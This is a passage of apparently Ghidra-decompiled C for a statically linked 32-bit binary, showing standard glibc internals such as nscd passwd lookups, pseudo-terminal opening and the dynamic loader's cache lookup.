  if (puVar5 != (undefined4 *)0x0) {
    memcpy(puVar5 + 2,pcVar7,*(size_t *)(unaff_EBP + -0x30));
    uVar9 = nss_parse_service_list();
    puVar5[1] = uVar9;
    *puVar5 = 0;
    if (*(int *)(unaff_EBP + -0x24) == 0) {
      **(undefined4 **)(unaff_EBP + -0x28) = puVar5;
      *(undefined4 **)(unaff_EBP + -0x24) = puVar5;
    }
    else {
      **(undefined4 **)(unaff_EBP + -0x24) = puVar5;
      *(undefined4 **)(unaff_EBP + -0x24) = puVar5;
    }
  }
LAB_080e5d17:
  if ((**(byte **)(unaff_EBP + -0x1c) & 0x10) != 0) goto LAB_080e5d1f;
  goto LAB_080e5cc0;
LAB_080e5d1f:
  free(*(void **)(unaff_EBP + -0x10));
  fclose(*(FILE **)(unaff_EBP + -0x1c));
LAB_080e5d31:
  piVar8 = *(int **)(unaff_EBP + -0x28);
  service_table = piVar8;
  if (piVar8 != (int *)0x0) goto LAB_080e5bb4;
LAB_080e5c2d:
  if (*unaff_ESI != 0) goto LAB_080e5bdf;
  goto LAB_080e5c33;
}

// ---- __readonly_area @ 080e5f14 ----

undefined8 __readonly_area(uint param_1,int param_2)

{
  char *pcVar1;
  char cVar2;
  uint uVar3;
  FILE *__stream;
  undefined4 uVar4;
  __ssize_t _Var5;
  uint uVar6;
  uint uVar7;
  char *local_20;
  char *local_1c;
  size_t local_18;
  char *local_14;
  
  uVar3 = param_2 + param_1;
  local_14 = "rc";
  __stream = fopen("/proc/self/maps","rc");
  if (__stream != (FILE *)0x0) {
    __fsetlocking(__stream,2);
    local_14 = (char *)0x0;
    local_18 = 0;
    pcVar1 = local_20;
    do {
      do {
        local_20 = pcVar1;
        pcVar1 = local_20;
        if ((__stream->_flags & 0x10) != 0) goto LAB_080e6018;
        _Var5 = getdelim(&local_14,&local_18,10,__stream);
        pcVar1 = local_20;
        if (_Var5 < 1) goto LAB_080e6018;
        uVar6 = __strtoul_internal(local_14,&local_1c,0x10,0);
        pcVar1 = local_20;
        if (local_1c == local_14) goto LAB_080e6018;
        cVar2 = *local_1c;
        local_1c = local_1c + 1;
        if (cVar2 != '-') goto LAB_080e6018;
        uVar7 = __strtoul_internal(local_1c,&local_20,0x10,0);
        pcVar1 = local_20;
        if ((local_20 == local_1c) || (pcVar1 = local_20 + 1, *local_20 != ' ')) goto LAB_080e6018;
      } while ((uVar3 <= uVar6) || (uVar7 <= param_1));
      pcVar1 = local_20 + 2;
      if ((local_20[1] != 'r') || (pcVar1 = local_20 + 3, local_20[2] != '-')) break;
      if (param_1 < uVar6) {
        if (uVar7 < uVar3) {
          param_2 = param_2 - (uVar7 - uVar6);
        }
        else {
          param_2 = param_2 - (uVar3 - uVar6);
        }
      }
      else {
        if (uVar3 <= uVar7) {
          param_2 = 0;
          break;
        }
        param_2 = param_2 - (uVar7 - param_1);
      }
    } while (param_2 != 0);
LAB_080e6018:
    local_20 = pcVar1;
    fclose(__stream);
    free(local_14);
    if (param_2 != 0) {
      uVar4 = 0xffffffff;
      goto LAB_080e5f42;
    }
  }
  uVar4 = 1;
LAB_080e5f42:
  return CONCAT44(local_14,uVar4);
}

// ---- nscd_getpw_r @ 080e6060 ----

int __regparm3
nscd_getpw_r(undefined4 param_1,undefined4 param_2,undefined4 param_3,int *param_4,int param_5,
            uint param_6,undefined4 *param_7)

{
  int *piVar1;
  int iVar2;
  code *pcVar3;
  int *piVar4;
  int iVar5;
  uint uVar6;
  undefined1 *puVar7;
  undefined4 *puVar8;
  uint uVar9;
  int in_GS_OFFSET;
  undefined4 auStackY_68 [2];
  undefined4 local_50;
  undefined4 local_4c;
  undefined4 local_48;
  int local_44;
  undefined1 *local_40;
  int local_3c;
  undefined1 local_38 [36];
  uint local_14;
  
  local_50 = param_3;
  local_4c = param_2;
  piVar4 = (int *)__nscd_get_map_ref(0xb,"passwd",&map_handle,&local_14);
  puVar8 = &local_50;
  do {
    if (piVar4 == (int *)0xffffffff) {
LAB_080e6134:
      local_44 = 0;
      local_40 = (undefined1 *)0xffffffff;
LAB_080e6142:
      *(undefined4 *)((int)puVar8 + -4) = 0x24;
      puVar7 = local_38;
      *(undefined1 **)((int)puVar8 + -8) = puVar7;
      *(undefined4 *)((int)puVar8 + -0xc) = local_50;
      *(undefined4 *)((int)puVar8 + -0x10) = local_4c;
      *(undefined4 *)((int)puVar8 + -0x14) = local_48;
      *(undefined4 *)((int)puVar8 + -0x18) = 0x80e6156;
      local_3c = __nscd_open_socket();
      if (local_3c != -1) goto LAB_080e60cb;
      __nss_not_use_nscd_passwd = 1;
      iVar5 = -1;
    }
    else {
      *(int **)((int)puVar8 + -4) = piVar4;
      *(undefined4 *)((int)puVar8 + -8) = local_4c;
      *(undefined4 *)((int)puVar8 + -0xc) = local_48;
      *(undefined4 *)((int)puVar8 + -0x10) = local_50;
      *(undefined4 *)((int)puVar8 + -0x14) = 0x80e60a4;
      iVar5 = __nscd_cache_search();
      if (iVar5 == 0) goto LAB_080e6134;
      puVar7 = (undefined1 *)(iVar5 + 0x18);
      local_44 = iVar5 + 0x3c;
      local_40 = puVar7 + *(int *)(iVar5 + 4);
      if (puVar7 == (undefined1 *)0x0) goto LAB_080e6142;
      local_3c = -1;
LAB_080e60cb:
      *param_7 = 0;
      if (*(int *)(puVar7 + 4) == -1) {
        __nss_not_use_nscd_passwd = 1;
        iVar5 = -1;
      }
      else if (*(int *)(puVar7 + 4) == 1) {
        param_4[2] = *(int *)(puVar7 + 0x10);
        param_4[3] = *(int *)(puVar7 + 0x14);
        *param_4 = param_5;
        iVar5 = *(int *)(puVar7 + 8);
        param_4[1] = param_5 + iVar5;
        iVar5 = param_5 + iVar5 + *(int *)(puVar7 + 0xc);
        param_4[4] = iVar5;
        iVar5 = iVar5 + *(int *)(puVar7 + 0x18);
        param_4[5] = iVar5;
        iVar5 = iVar5 + *(int *)(puVar7 + 0x1c);
        param_4[6] = iVar5;
        uVar9 = (iVar5 + *(int *)(puVar7 + 0x20)) - param_5;
        if (local_40 < (undefined1 *)(uVar9 + local_44)) {
LAB_080e6248:
          iVar5 = -1;
        }
        else if (param_6 < uVar9) {
          *(undefined4 *)(in_GS_OFFSET + -0x18) = 0x22;
          iVar5 = 0x22;
        }
        else if (local_44 == 0) {
          *(uint *)((int)puVar8 + -4) = uVar9;
          *(int *)((int)puVar8 + -8) = param_5;
          *(int *)((int)puVar8 + -0xc) = local_3c;
          *(undefined4 *)((int)puVar8 + -0x10) = 0x80e625e;
          uVar6 = __readall();
          if (uVar9 == uVar6) {
            *param_7 = param_4;
            iVar5 = 0;
          }
          else {
            *(undefined4 *)(in_GS_OFFSET + -0x18) = 2;
            iVar5 = 2;
          }
        }
        else {
          *(uint *)((int)puVar8 + -4) = uVar9;
          *(int *)((int)puVar8 + -8) = local_44;
          *(int *)((int)puVar8 + -0xc) = param_5;
          *(undefined4 *)((int)puVar8 + -0x10) = 0x80e61e6;
          memcpy(*(void **)((int)puVar8 + -0xc),*(void **)((int)puVar8 + -8),
                 *(size_t *)((int)puVar8 + -4));
          if ((((*(char *)(*param_4 + -1 + *(int *)(puVar7 + 8)) != '\0') ||
               (*(char *)(param_4[1] + -1 + *(int *)(puVar7 + 0xc)) != '\0')) ||
              (*(char *)(param_4[4] + -1 + *(int *)(puVar7 + 0x18)) != '\0')) ||
             ((*(char *)(param_4[5] + -1 + *(int *)(puVar7 + 0x1c)) != '\0' ||
              (*(char *)(param_4[6] + -1 + *(int *)(puVar7 + 0x20)) != '\0')))) goto LAB_080e6248;
          *param_7 = param_4;
          iVar5 = 0;
        }
      }
      else {
        *(undefined4 *)(in_GS_OFFSET + -0x18) = 2;
        iVar5 = 0;
      }
      if (local_3c != -1) {
        pcVar3 = (code *)swi(0x80);
        (*pcVar3)();
        puVar8 = (undefined4 *)((int)puVar8 + 4);
      }
    }
    if (piVar4 == (int *)0xffffffff) {
      return iVar5;
    }
    uVar9 = *(uint *)(*piVar4 + 8);
    if (uVar9 == local_14) {
      LOCK();
      piVar1 = piVar4 + 3;
      iVar2 = *piVar1;
      *piVar1 = *piVar1 + -1;
      UNLOCK();
      if (iVar2 != 1) {
        return iVar5;
      }
      *(int **)((int)puVar8 + -4) = piVar4;
      *(undefined4 *)((int)puVar8 + -8) = 0x80e617a;
      __nscd_unmap();
      return iVar5;
    }
    local_14 = uVar9;
    if (iVar5 == -1) {
      return -1;
    }
    if ((uVar9 & 1) != 0) {
      *(int **)((int)puVar8 + -4) = piVar4;
      *(undefined4 *)((int)puVar8 + -8) = 0x80e62ac;
      __nscd_unmap();
      piVar4 = (int *)0xffffffff;
    }
    *(int **)((int)puVar8 + -4) = param_4;
    *(undefined4 *)((int)puVar8 + -8) = 0x80e628c;
    free(*(void **)((int)puVar8 + -4));
  } while( true );
}

// ---- open_socket @ 080e6fcc ----

int open_socket(void)

{
  code *pcVar1;
  int __fd;
  uint uVar2;
  int iVar3;
  char *pcVar4;
  char *pcVar5;
  int in_GS_OFFSET;
  sockaddr local_86 [6];
  pollfd local_18;
  
  __fd = socket(1,1,0);
  if (-1 < __fd) {
    uVar2 = fcntl(__fd,3);
    if (uVar2 != 0xffffffff) {
      fcntl(__fd,4,uVar2 | 0x800);
    }
    local_86[0].sa_family = 1;
    pcVar4 = "/var/run/nscd/socket";
    pcVar5 = local_86[0].sa_data;
    for (iVar3 = 5; iVar3 != 0; iVar3 = iVar3 + -1) {
      *(undefined4 *)pcVar5 = *(undefined4 *)pcVar4;
      pcVar4 = pcVar4 + 4;
      pcVar5 = pcVar5 + 4;
    }
    *pcVar5 = *pcVar4;
    iVar3 = connect(__fd,local_86,0x6e);
    if ((-1 < iVar3) || (*(int *)(in_GS_OFFSET + -0x18) == 0x73)) {
      local_18.events = 0x1c;
      local_18.fd = __fd;
      iVar3 = poll(&local_18,1,5000);
      if (0 < iVar3) {
        return __fd;
      }
    }
    pcVar1 = (code *)swi(0x80);
    (*pcVar1)();
  }
  return -1;
}

// ---- __nscd_open_socket @ 080e714c ----

int __nscd_open_socket(undefined4 param_1,int param_2,undefined4 param_3,void *param_4,
                      size_t param_5)

{
  undefined4 uVar1;
  code *pcVar2;
  int __fd;
  ssize_t sVar3;
  int iVar4;
  size_t sVar5;
  int in_GS_OFFSET;
  iovec local_34;
  undefined4 local_2c;
  int local_28;
  undefined4 local_24;
  undefined4 local_20;
  int local_1c;
  pollfd local_18;
  
  uVar1 = *(undefined4 *)(in_GS_OFFSET + -0x18);
  __fd = open_socket();
  if (-1 < __fd) {
    local_24 = 2;
    local_20 = param_3;
    local_1c = param_2;
    local_34.iov_base = &local_24;
    local_34.iov_len = 0xc;
    local_2c = param_1;
    local_28 = param_2;
    do {
      sVar3 = writev(__fd,&local_34,2);
      if (sVar3 != -1) break;
    } while (*(int *)(in_GS_OFFSET + -0x18) == 4);
    if (param_2 + 0xc == sVar3) {
      local_18.events = 0x19;
      local_18.fd = __fd;
      iVar4 = poll(&local_18,1,5000);
      if (0 < iVar4) {
        do {
          sVar5 = read(__fd,param_4,param_5);
          if (sVar5 != 0xffffffff) break;
        } while (*(int *)(in_GS_OFFSET + -0x18) == 4);
        if (param_5 == sVar5) {
          return __fd;
        }
      }
    }
    pcVar2 = (code *)swi(0x80);
    (*pcVar2)();
  }
  *(undefined4 *)(in_GS_OFFSET + -0x18) = uVar1;
  return -1;
}

// ---- posix_openpt @ 080e76a0 ----

int posix_openpt(int __oflag)

{
  int __fd;
  int iVar1;
  int in_GS_OFFSET;
  statfs local_4c;
  
  if (have_no_dev_ptmx_5262 == 0) {
    __fd = open("/dev/ptmx",__oflag);
    if (__fd != -1) {
      if (devpts_mounted_5265 == 0) {
        iVar1 = statfs("/dev/pts",&local_4c);
        if (((iVar1 != 0) || (local_4c.f_type != 0x1cd1)) &&
           ((iVar1 = statfs("/dev/",&local_4c), iVar1 != 0 || (local_4c.f_type != 0x1373)))) {
          close(__fd);
          have_no_dev_ptmx_5262 = 1;
          return -1;
        }
      }
      devpts_mounted_5265 = 1;
      return __fd;
    }
    if ((*(int *)(in_GS_OFFSET + -0x18) == 2) || (*(int *)(in_GS_OFFSET + -0x18) == 0x13)) {
      have_no_dev_ptmx_5262 = 1;
    }
  }
  return -1;
}

// ---- __bsd_getpt @ 080e7764 ----

void __bsd_getpt(void)

{
  int iVar1;
  char *pcVar2;
  int in_GS_OFFSET;
  char *local_20;
  char local_1b [9];
  char local_12;
  undefined1 local_11;
  
  builtin_strncpy(local_1b,"/dev/pty",8);
  local_11 = 0;
  local_1b[8] = 'p';
  local_20 = "pqrstuvwxyzabcde";
  do {
    local_12 = '0';
    pcVar2 = "0123456789abcdef";
    do {
      iVar1 = open(local_1b,2);
      if (iVar1 != -1) {
        return;
      }
      if (*(int *)(in_GS_OFFSET + -0x18) == 2) {
        return;
      }
      local_12 = pcVar2[1];
      pcVar2 = pcVar2 + 1;
    } while (local_12 != '\0');
    local_1b[8] = local_20[1];
    local_20 = local_20 + 1;
    if (local_1b[8] == '\0') {
      *(undefined4 *)(in_GS_OFFSET + -0x18) = 2;
      return;
    }
  } while( true );
}

// ---- getpt @ 080e77dc ----
int getpt(void)

{
  int iVar1;
  int iVar2;
  char *pcVar3;
  int in_GS_OFFSET;
  char *local_54;
  statfs local_50;
  
  if (have_no_dev_ptmx_5262 == 0) {
    iVar1 = open("/dev/ptmx",2);
    if (iVar1 == -1) {
      if ((*(int *)(in_GS_OFFSET + -0x18) == 2) || (*(int *)(in_GS_OFFSET + -0x18) == 0x13)) {
        have_no_dev_ptmx_5262 = 1;
      }
    }
    else {
      if (((devpts_mounted_5265 != 0) ||
          ((iVar2 = statfs("/dev/pts",&local_50), iVar2 == 0 && (local_50.f_type == 0x1cd1)))) ||
         ((iVar2 = statfs("/dev/",&local_50), iVar2 == 0 && (local_50.f_type == 0x1373)))) {
        devpts_mounted_5265 = 1;
        return iVar1;
      }
      close(iVar1);
      have_no_dev_ptmx_5262 = 1;
    }
  }
  local_50.f_type = 0x7665642f;
  local_50.f_bsize = 0x7974702f;
  local_50.f_blocks._2_1_ = 0;
  local_50.f_blocks._0_1_ = 'p';
  local_54 = "pqrstuvwxyzabcde";
  do {
    local_50.f_blocks._1_1_ = '0';
    pcVar3 = "0123456789abcdef";
    do {
      iVar1 = open((char *)&local_50,2);
      if (iVar1 != -1) {
        return iVar1;
      }
      if (*(int *)(in_GS_OFFSET + -0x18) == 2) {
        return -1;
      }
      local_50.f_blocks._1_1_ = pcVar3[1];
      pcVar3 = pcVar3 + 1;
    } while (local_50.f_blocks._1_1_ != '\0');
    local_50.f_blocks._0_1_ = local_54[1];
    local_54 = local_54 + 1;
    if ((char)local_50.f_blocks == '\0') {
      *(undefined4 *)(in_GS_OFFSET + -0x18) = 2;
      return -1;
    }
  } while( true );
}

// ---- expand_dynamic_string_token @ 080e9b84 ----

void * __regparm3 expand_dynamic_string_token(int param_1,char *param_2)

{
  char cVar1;
  char *pcVar2;
  void *pvVar3;
  int iVar4;
  uint uVar5;
  uint uVar6;
  
  pcVar2 = strchr(param_2,0x24);
  if ((pcVar2 == (char *)0x0) || (iVar4 = _dl_dst_count(pcVar2,1), iVar4 == 0)) {
    uVar5 = 0xffffffff;
    pcVar2 = param_2;
    do {
      if (uVar5 == 0) break;
      uVar5 = uVar5 - 1;
      cVar1 = *pcVar2;
      pcVar2 = pcVar2 + 1;
    } while (cVar1 != '\0');
    pvVar3 = malloc(~uVar5);
    if (pvVar3 != (void *)0x0) {
      pvVar3 = memcpy(pvVar3,param_2,~uVar5);
      return pvVar3;
    }
    return (void *)0x0;
  }
  uVar5 = 0xffffffff;
  pcVar2 = param_2;
  do {
    if (uVar5 == 0) break;
    uVar5 = uVar5 - 1;
    cVar1 = *pcVar2;
    pcVar2 = pcVar2 + 1;
  } while (cVar1 != '\0');
  pcVar2 = *(char **)(param_1 + 0x198);
  if (pcVar2 == (char *)0x0) {
    pcVar2 = (char *)_dl_get_origin();
    *(char **)(param_1 + 0x198) = pcVar2;
    if (pcVar2 + -1 < (char *)0xfffffffe) goto LAB_080e9c0c;
  }
  else if (pcVar2 != (char *)0xffffffff) {
LAB_080e9c0c:
    uVar6 = 0xffffffff;
    do {
      if (uVar6 == 0) break;
      uVar6 = uVar6 - 1;
      cVar1 = *pcVar2;
      pcVar2 = pcVar2 + 1;
    } while (cVar1 != '\0');
    uVar6 = ~uVar6 - 1;
    goto LAB_080e9c1d;
  }
  uVar6 = 0;
LAB_080e9c1d:
  if (uVar6 < _dl_platformlen) {
    uVar6 = _dl_platformlen;
  }
  iVar4 = (uVar6 - 7) * iVar4;
  pvVar3 = malloc(~uVar5 + iVar4);
  if (pvVar3 != (void *)0x0) {
    pvVar3 = (void *)_dl_dst_substitute(param_1,param_2,pvVar3,1,iVar4);
    return pvVar3;
  }
  return (void *)0x0;
}

// ---- _dl_load_cache_lookup @ 080eaacc ----

char * __regparm3 _dl_load_cache_lookup(char *param_1)

{
  int iVar1;
  uint uVar2;
  int *piVar3;
  char cVar4;
  char cVar5;
  undefined1 *__s2;
  char *pcVar6;
  int iVar7;
  char *pcVar8;
  char *pcVar9;
  char *pcVar10;
  bool bVar11;
  uint local_b4;
  uint local_b0;
  char *local_ac;
  int local_88;
  int local_84;
  int local_80;
  char *local_74;
  uint local_70;
  uint local_6c;
  int local_68;
  char *local_64;
  char *local_5c;
  int local_58;
  int local_44;
  char *local_40;
  char *local_3c;
  char *local_38;
  int local_34;
  int local_30;
  int local_2c;
  int local_28;
  int local_24;
  int local_18;
  int local_14;
  
  if (((byte)_dl_debug_mask & 1) != 0) {
    _dl_debug_printf(" search cache=%s\n","/etc/ld.so.cache");
  }
  local_ac = cache;
  pcVar9 = cache_new;
  if (cache == (char *)0x0) {
    local_ac = (char *)_dl_sysdep_read_whole_file();
    if (local_ac != (char *)0xffffffff) {
      bVar11 = cachesize == 0x10;
      if (0x10 < cachesize) {
        iVar7 = 0xb;
        pcVar9 = local_ac;
        pcVar10 = "ld.so-1.7.0";
        do {
          if (iVar7 == 0) break;
          iVar7 = iVar7 + -1;
          bVar11 = *pcVar9 == *pcVar10;
          pcVar9 = pcVar9 + 1;
          pcVar10 = pcVar10 + 1;
        } while (bVar11);
        if (bVar11) {
          uVar2 = *(int *)(local_ac + 0xc) * 0xc + 0x40;
          bVar11 = cachesize == uVar2;
          if (uVar2 <= cachesize) {
            iVar7 = 0x14;
            pcVar9 = local_ac + *(int *)(local_ac + 0xc) * 0xc + 0x10;
            pcVar10 = "glibc-ld.so.cache1.1";
            do {
              if (iVar7 == 0) break;
              iVar7 = iVar7 + -1;
              bVar11 = *pcVar9 == *pcVar10;
              pcVar9 = pcVar9 + 1;
              pcVar10 = pcVar10 + 1;
            } while (bVar11);
            pcVar9 = local_ac + *(int *)(local_ac + 0xc) * 0xc + 0x10;
            if (bVar11) goto LAB_080eaafe;
          }
          cache_new = (char *)0xffffffff;
          pcVar9 = cache_new;
          goto LAB_080eaafe;
        }
      }
      bVar11 = cachesize == 0x30;
      if (0x30 < cachesize) {
        iVar7 = 0x14;
        pcVar9 = local_ac;
        pcVar10 = "glibc-ld.so.cache1.1";
        do {
          if (iVar7 == 0) break;
          iVar7 = iVar7 + -1;
          bVar11 = *pcVar9 == *pcVar10;
          pcVar9 = pcVar9 + 1;
          pcVar10 = pcVar10 + 1;
        } while (bVar11);
        pcVar9 = local_ac;
        if (bVar11) goto LAB_080eaafe;
      }
      munmap(local_ac,cachesize);
    }
    cache = (char *)0xffffffff;
  }
  else {
LAB_080eaafe:
    cache_new = pcVar9;
    pcVar10 = _dl_platform;
    pcVar9 = cache_new;
    cache = local_ac;
    if (local_ac != (char *)0xffffffff) {
      if (cache_new == (char *)0xffffffff) {
        pcVar9 = local_ac + *(int *)(local_ac + 0xc) * 0xc + 0x10;
        pcVar10 = local_ac + (cachesize - (int)pcVar9);
        local_84 = *(int *)(local_ac + 0xc) + -1;
        if (-1 < local_84) {
          local_2c = local_84 / 2;
          pcVar6 = *(char **)(local_ac + local_2c * 0xc + 0x14);
          if (pcVar6 < pcVar10) {
            local_14 = 0;
            do {
              pcVar6 = pcVar9 + (int)pcVar6;
              cVar5 = *pcVar6;
              cVar4 = *param_1;
              pcVar8 = param_1;
              do {
                while( true ) {
                  if (cVar4 == '\0') {
                    local_58 = -(int)cVar5;
                    goto LAB_080eae3e;
                  }
                  if ((byte)(cVar4 - 0x30U) < 10) break;
                  if ((byte)(cVar5 - 0x30U) < 10) {
                    local_58 = -1;
                    goto LAB_080eae46;
                  }
                  if (cVar5 != cVar4) {
                    local_58 = (int)cVar4 - (int)cVar5;
                    goto LAB_080eae3e;
                  }
                  pcVar8 = pcVar8 + 1;
                  pcVar6 = pcVar6 + 1;
                  cVar5 = *pcVar6;
                  cVar4 = *pcVar8;
                }
                if (9 < (byte)(cVar5 - 0x30U)) {
                  local_58 = 1;
                  goto LAB_080eae46;
                }
                local_58 = cVar4 + -0x30;
                pcVar8 = pcVar8 + 1;
                iVar7 = cVar5 + -0x30;
                pcVar6 = pcVar6 + 1;
                cVar4 = *pcVar8;
                if (9 < (byte)(cVar4 - 0x30U)) goto LAB_080eae2b;
                do {
                  local_58 = cVar4 + -0x30 + local_58 * 10;
                  pcVar8 = pcVar8 + 1;
                  cVar4 = *pcVar8;
                } while ((byte)(cVar4 - 0x30U) < 10);
                cVar5 = *pcVar6;
                while ((byte)(cVar5 - 0x30U) < 10) {
                  iVar7 = cVar5 + -0x30 + iVar7 * 10;
                  pcVar6 = pcVar6 + 1;
LAB_080eae2b:
                  cVar5 = *pcVar6;
                }
              } while (local_58 == iVar7);
              local_58 = local_58 - iVar7;
LAB_080eae3e:
              if (local_58 == 0) {
                if (0 < local_2c) {
                  pcVar6 = *(char **)(local_ac + (local_2c + -1) * 0xc + 0x14);
                  if (pcVar6 < pcVar10) {
                    local_38 = local_ac + local_2c * 0xc + -8;
                    local_30 = local_2c;
                    local_34 = local_2c + -1;
                    goto LAB_080eb382;
                  }
                }
                local_30 = local_2c;
                goto LAB_080eb46c;
              }
LAB_080eae46:
              if (local_58 < 0) {
                local_14 = local_2c + 1;
              }
              else {
                local_84 = local_2c + -1;
              }
              if (local_84 < local_14) break;
              local_2c = (local_84 + local_14) / 2;
              pcVar6 = *(char **)(local_ac + local_2c * 0xc + 0x14);
            } while (pcVar6 < pcVar10);
          }
        }
      }
      else {
        local_ac = local_ac + (cachesize - (int)cache_new);
        if (_dl_platform != (char *)0x0) {
          __s2 = _dl_x86_platforms;
          iVar7 = 0;
          do {
            iVar1 = strcmp(pcVar10,__s2);
            if (iVar1 == 0) {
              local_70 = iVar7 + 0x30;
              local_6c = (int)local_70 >> 0x1f;
              if (iVar7 != -0x31) {
                bVar11 = (local_70 & 0x20) == 0;
                local_6c = (uint)!bVar11 << ((byte)local_70 & 0x1f);
                local_70 = (uint)bVar11 << ((byte)local_70 & 0x1f);
              }
              goto LAB_080eab69;
            }
            iVar7 = iVar7 + 1;
            __s2 = __s2 + 5;
          } while (iVar7 != 4);
        }
        local_70 = 0xffffffff;
        local_6c = 0xffffffff;
LAB_080eab69:
        local_18 = *(int *)(pcVar9 + 0x14) + -1;
        if (-1 < local_18) {
          local_24 = local_18 / 2;
          pcVar10 = *(char **)(pcVar9 + local_24 * 0x18 + 0x34);
          if (pcVar10 < local_ac) {
            local_88 = 0;
            do {
              pcVar10 = pcVar9 + (int)pcVar10;
              cVar5 = *pcVar10;
              cVar4 = *param_1;
              pcVar6 = param_1;
              do {
                while( true ) {
                  if (cVar4 == '\0') {
                    local_68 = -(int)cVar5;
                    goto LAB_080eac46;
                  }
                  if ((byte)(cVar4 - 0x30U) < 10) break;
                  if ((byte)(cVar5 - 0x30U) < 10) {
                    local_68 = -1;
                    goto LAB_080eac4e;
                  }
                  if (cVar4 != cVar5) {
                    local_68 = (int)cVar4 - (int)cVar5;
                    goto LAB_080eac46;
                  }
                  pcVar10 = pcVar10 + 1;
                  cVar5 = *pcVar10;
                  cVar4 = pcVar6[1];
                  pcVar6 = pcVar6 + 1;
                }
                if (9 < (byte)(cVar5 - 0x30U)) {
                  local_68 = 1;
                  goto LAB_080eac4e;
                }
                local_68 = cVar4 + -0x30;
                pcVar6 = pcVar6 + 1;
                iVar7 = cVar5 + -0x30;
                pcVar10 = pcVar10 + 1;
                cVar4 = *pcVar6;
                if (9 < (byte)(cVar4 - 0x30U)) goto LAB_080eac33;
                do {
                  local_68 = cVar4 + -0x30 + local_68 * 10;
                  pcVar6 = pcVar6 + 1;
                  cVar4 = *pcVar6;
                } while ((byte)(cVar4 - 0x30U) < 10);
                cVar5 = *pcVar10;
                while ((byte)(cVar5 - 0x30U) < 10) {
                  iVar7 = cVar5 + -0x30 + iVar7 * 10;
                  pcVar10 = pcVar10 + 1;
LAB_080eac33:
                  cVar5 = *pcVar10;
                }
              } while (iVar7 == local_68);
              local_68 = local_68 - iVar7;
LAB_080eac46:
              if (local_68 == 0) {
                if (0 < local_24) {
                  local_64 = *(char **)(pcVar9 + (local_24 + -1) * 0x18 + 0x34);
                  if (local_64 < local_ac) {
                    local_40 = pcVar9 + local_24 * 0x18;
                    local_80 = local_24;
                    local_28 = local_24 + -1;
                    goto LAB_080eafdf;
                  }
                }
                local_80 = local_24;
                goto LAB_080eb0d3;
              }
LAB_080eac4e:
              if (local_68 < 0) {
                local_88 = local_24 + 1;
              }
              else {
                local_18 = local_24 + -1;
              }
              if (local_18 < local_88) break;
              local_24 = (local_88 + local_18) / 2;
              pcVar10 = *(char **)(pcVar9 + local_24 * 0x18 + 0x34);
            } while (pcVar10 < local_ac);
          }
        }
      }
      local_74 = (char *)0x0;
      goto LAB_080eab7f;
    }
  }
  return (char *)0x0;
LAB_080eb382:
  pcVar6 = pcVar9 + (int)pcVar6;
  cVar5 = *pcVar6;
  cVar4 = *param_1;
  pcVar8 = param_1;
  do {
    while( true ) {
      if (cVar4 == '\0') {
        iVar7 = -(int)cVar5;
        goto LAB_080eb416;
      }
      if ((byte)(cVar4 - 0x30U) < 10) break;
      if ((byte)(cVar5 - 0x30U) < 10) goto LAB_080eb46c;
      if (cVar5 != cVar4) {
        iVar7 = (int)cVar4 - (int)cVar5;
        goto LAB_080eb416;
      }
      pcVar8 = pcVar8 + 1;
      pcVar6 = pcVar6 + 1;
      cVar5 = *pcVar6;
      cVar4 = *pcVar8;
    }
    if (9 < (byte)(cVar5 - 0x30U)) goto LAB_080eb46c;
    iVar7 = cVar4 + -0x30;
    pcVar8 = pcVar8 + 1;
    iVar1 = cVar5 + -0x30;
    pcVar6 = pcVar6 + 1;
    cVar4 = *pcVar8;
    while ((byte)(cVar4 - 0x30U) < 10) {
      iVar7 = cVar4 + -0x30 + iVar7 * 10;
      pcVar8 = pcVar8 + 1;
      cVar4 = *pcVar8;
    }
    cVar5 = *pcVar6;
    while ((byte)(cVar5 - 0x30U) < 10) {
      iVar1 = cVar5 + -0x30 + iVar1 * 10;
      pcVar6 = pcVar6 + 1;
      cVar5 = *pcVar6;
    }
  } while (iVar7 == iVar1);
  iVar7 = iVar7 - iVar1;
LAB_080eb416:
  if (iVar7 != 0) goto LAB_080eb46c;
  if (local_34 < 1) goto LAB_080eb5f5;
  pcVar6 = *(char **)(local_38 + 4);
  local_38 = local_38 + -0xc;
  if (pcVar10 <= pcVar6) goto LAB_080eb5f5;
  local_30 = local_34;
  local_34 = local_34 + -1;
  goto LAB_080eb382;
LAB_080eb5f5:
  local_30 = local_34;
LAB_080eb46c:
  local_3c = local_ac + local_30 * 0xc + 0x18;
  local_74 = (char *)0x0;
  do {
    if (local_2c < local_30) {
      if (pcVar10 <= *(char **)(local_3c + -4)) break;
      pcVar6 = pcVar9 + (int)*(char **)(local_3c + -4);
      cVar5 = *pcVar6;
      cVar4 = *param_1;
      pcVar8 = param_1;
      do {
        while( true ) {
          if (cVar4 == '\0') {
            iVar7 = -(int)cVar5;
            goto LAB_080eb549;
          }
          if ((byte)(cVar4 - 0x30U) < 10) break;
          if ((byte)(cVar5 - 0x30U) < 10) goto LAB_080eab7f;
          if (cVar4 != cVar5) {
            iVar7 = (int)cVar4 - (int)cVar5;
            goto LAB_080eb549;
          }
          pcVar8 = pcVar8 + 1;
          pcVar6 = pcVar6 + 1;
          cVar5 = *pcVar6;
          cVar4 = *pcVar8;
        }
        if (9 < (byte)(cVar5 - 0x30U)) goto LAB_080eab7f;
        iVar7 = cVar4 + -0x30;
        pcVar8 = pcVar8 + 1;
        iVar1 = cVar5 + -0x30;
        pcVar6 = pcVar6 + 1;
        cVar4 = *pcVar8;
        while ((byte)(cVar4 - 0x30U) < 10) {
          iVar7 = cVar4 + -0x30 + iVar7 * 10;
          pcVar8 = pcVar8 + 1;
          cVar4 = *pcVar8;
        }
        cVar5 = *pcVar6;
        while ((byte)(cVar5 - 0x30U) < 10) {
          iVar1 = cVar5 + -0x30 + iVar1 * 10;
          pcVar6 = pcVar6 + 1;
          cVar5 = *pcVar6;
        }
      } while (iVar7 == iVar1);
      iVar7 = iVar7 - iVar1;
LAB_080eb549:
      if (iVar7 != 0) break;
    }
    iVar7 = *(int *)(local_3c + -8);
    if (((((iVar7 == 1) || (iVar7 == 3)) && (*(char **)local_3c < pcVar10)) &&
        ((local_74 == (char *)0x0 || (iVar7 == _dl_correct_cache_id)))) &&
       (local_74 = pcVar9 + (int)*(char **)local_3c, iVar7 == _dl_correct_cache_id)) break;
    local_30 = local_30 + 1;
    local_3c = local_3c + 0xc;
  } while (local_30 <= local_84);
  goto LAB_080eab7f;
LAB_080eafdf:
  local_64 = pcVar9 + (int)local_64;
  cVar5 = *local_64;
  cVar4 = *param_1;
  pcVar10 = param_1;
  do {
    while( true ) {
      if (cVar4 == '\0') {
        iVar7 = -(int)cVar5;
        goto LAB_080eb060;
      }
